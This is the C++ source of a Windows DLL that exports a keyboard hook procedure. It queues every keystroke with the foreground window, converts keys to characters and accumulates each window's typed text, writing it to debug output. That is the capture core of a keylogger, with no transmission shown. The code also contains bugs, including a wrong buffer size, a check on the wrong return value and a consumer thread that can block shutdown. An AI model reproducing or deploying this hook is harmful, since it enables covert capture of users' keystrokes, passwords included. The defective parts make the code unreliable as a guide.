// dllmain.cpp : Defines the entry point for the DLL application.
#include "pch.h"
#include <windows.h>
#include <iostream>
#include <tchar.h>
#include <stdio.h>
#include <map>
#include <string>
#include <mutex>
#include <queue>
#include <atomic>

std::mutex g_bufferMutex;  // to make it thread-safe
std::map<HWND, std::string> g_accums; // map to store window titles

//defind message queue 
struct KeyProcParams {
    HWND windowHwnd;
    int nConde;
    WPARAM wParam;
    LPARAM lParam;
};
std::queue<KeyProcParams> q_messages;
std::mutex key_mtx;
std::condition_variable cv_keyboard;
std::atomic<bool> running{ false };
std::thread consumerThread;

void AppendKey(CHAR key, HWND hwnd) {
    std::lock_guard<std::mutex> lock(g_bufferMutex);
    std::string newString("");
    // Check if already in map
    auto it = g_accums.find(hwnd);
    if (it != g_accums.end()) {
        newString = it->second;
    }
    newString += key;
    g_accums[hwnd] = newString; // update map
    OutputDebugStringA(newString.c_str());
}


BOOL shift_active() {
	return GetKeyState(VK_LSHIFT) & 0x8000 || GetKeyState(VK_RSHIFT) & 0x8000;
}
BOOL capital_active() {
    return (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
}
BOOL getWindowName(PCHAR result, int resultSize, HWND hwnd) {

    GetWindowTextA(hwnd, result, sizeof(result));
    // GetWindowTextA returns the number of characters copied (excluding null terminator)
    int len = GetWindowTextA(hwnd, result, resultSize);
    if (len == 0) {
        // Could be empty title or an error
        DWORD err = GetLastError();
        if (err != 0) {
            OutputDebugStringA("GetWindowTextA failed\n");
            return FALSE;
        }
        // else: empty title is valid
        result[0] = '\0';
    }
    return TRUE;
}
struct KeyEvent {
    WORD repeatCount;
	BYTE scanCode;
	BOOL extended;
	BOOL contextCode;
	BOOL previousKeyState;
	BOOL transitionState;
};
void printKeyEvent(const KeyEvent& ke) {
    CHAR buffer[256];
    sprintf_s(buffer,
        "Repeat:%d Scan:%d Ext:%d Alt:%d Prev:%d State:%s\n",
        ke.repeatCount,
        (int)ke.scanCode,
        ke.extended,
        ke.contextCode,
        ke.previousKeyState,
        ke.transitionState ? "KeyUp" : "KeyDown"
    );
    OutputDebugStringA(buffer);
}
void translateKeyClck(KeyProcParams *kpp) {
    if (kpp->nConde == HC_ACTION) {
        if ((kpp->lParam & 0x80000000) == 0) {
            KeyEvent ke;
            ke.repeatCount = kpp->lParam & 0xFFFF;
            ke.scanCode = (kpp->lParam >> 16) & 0xFF;
            ke.extended = (kpp->lParam >> 24) & 0x01;
            ke.contextCode = (kpp->lParam >> 29) & 0x01;
            ke.previousKeyState = (kpp->lParam >> 30) & 0x01;
            ke.transitionState = (kpp->lParam >> 31) & 0x01;
            BYTE lpKeyState[256];
            BOOL res;
            res = GetKeyboardState(lpKeyState);
            if (res == 0) {
                OutputDebugStringA("GetKeyboardState failed\n");
            }
            //check if ctrl, alt or win is down
            BOOL ctrlDown = (lpKeyState[VK_CONTROL] & 0x80) != 0;
            BOOL altDown = (lpKeyState[VK_MENU] & 0x80) != 0;
            BOOL winDown = (lpKeyState[VK_LWIN] & 0x80) != 0 || (lpKeyState[VK_RWIN] & 0x80) != 0;
            if (ctrlDown || altDown || winDown) {
                return;
            }
            // ignore modifier keys
            if (kpp->wParam == VK_SHIFT || kpp->wParam == VK_CONTROL || kpp->wParam == VK_MENU ||
                kpp->wParam == VK_LWIN || kpp->wParam == VK_RWIN) {
                return;
            }
            if (shift_active()) {
                lpKeyState[VK_SHIFT] |= 0x80;
            }
            else {
                lpKeyState[VK_SHIFT] &= ~0x80;
            }
            if (capital_active()) {
                lpKeyState[VK_CAPITAL] |= 0x01;
            }
            else {
                lpKeyState[VK_CAPITAL] &= ~0x01;
            }

            CHAR key;
            int AsciiRes = ToAscii((DWORD)kpp->wParam, (DWORD)(ke.scanCode), lpKeyState, (LPWORD)&key, 0);
            if (res == 0) {
                OutputDebugStringA("ToAscii failed\n");
                return;
            }
            else if (res == 2) {
                OutputDebugStringA("Dead key\n");
                return;
            }
            //CHAR buff[2] = { key, 0 };
            //OutputDebugStringA(buff);
            AppendKey(key, kpp->windowHwnd);
        }
    }
}
// Consumer thread function
void consumer() {
    while (running) {
        std::unique_lock<std::mutex> lock(key_mtx);
        cv_keyboard.wait(lock, [] { return !q_messages.empty(); });  // wait until queue has dat
        KeyProcParams data = q_messages.front();
        q_messages.pop();
        translateKeyClck(&data);
        lock.unlock();  // unlock before printing
    }
}

extern "C" __declspec(dllexport) LRESULT CALLBACK MyWndProc(int nConde, WPARAM wParam, LPARAM lparam) {
        //DWORD vkCode = (DWORD)wParam;
        //char buf[64];
        //sprintf_s(buf, sizeof(buf), "Key UP: VK=%lu\n", vkCode);
        HWND hwnd = GetForegroundWindow();
        KeyProcParams kpp;
        kpp.lParam = lparam;
        kpp.nConde = nConde;
        kpp.wParam = wParam;
        kpp.windowHwnd = hwnd;
        {
            std::lock_guard<std::mutex> lock(key_mtx);  // lock queue
            q_messages.push(kpp);  // insert immediately
        }
        cv_keyboard.notify_all();  // wake up consumer
        return CallNextHookEx(NULL, nConde, wParam, lparam);
}

BOOL APIENTRY DllMain( HMODULE hModule,
                       DWORD  ul_reason_for_call,
                       LPVOID lpReserved
                     )
    
{
    if (ul_reason_for_call == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hModule);
        running = true;
        consumerThread = std::thread(consumer);
        return TRUE;
    }
    else if (ul_reason_for_call == DLL_THREAD_ATTACH) {
        
        return TRUE;
    }
    else if (ul_reason_for_call == DLL_THREAD_DETACH) {
        return TRUE;
    }
    else if (ul_reason_for_call == DLL_PROCESS_DETACH) {
        running = false;
        if (consumerThread.joinable()) {
            consumerThread.join();  // wait until thread finishes cleanly
        }
        return TRUE;
    }
    return TRUE;

}

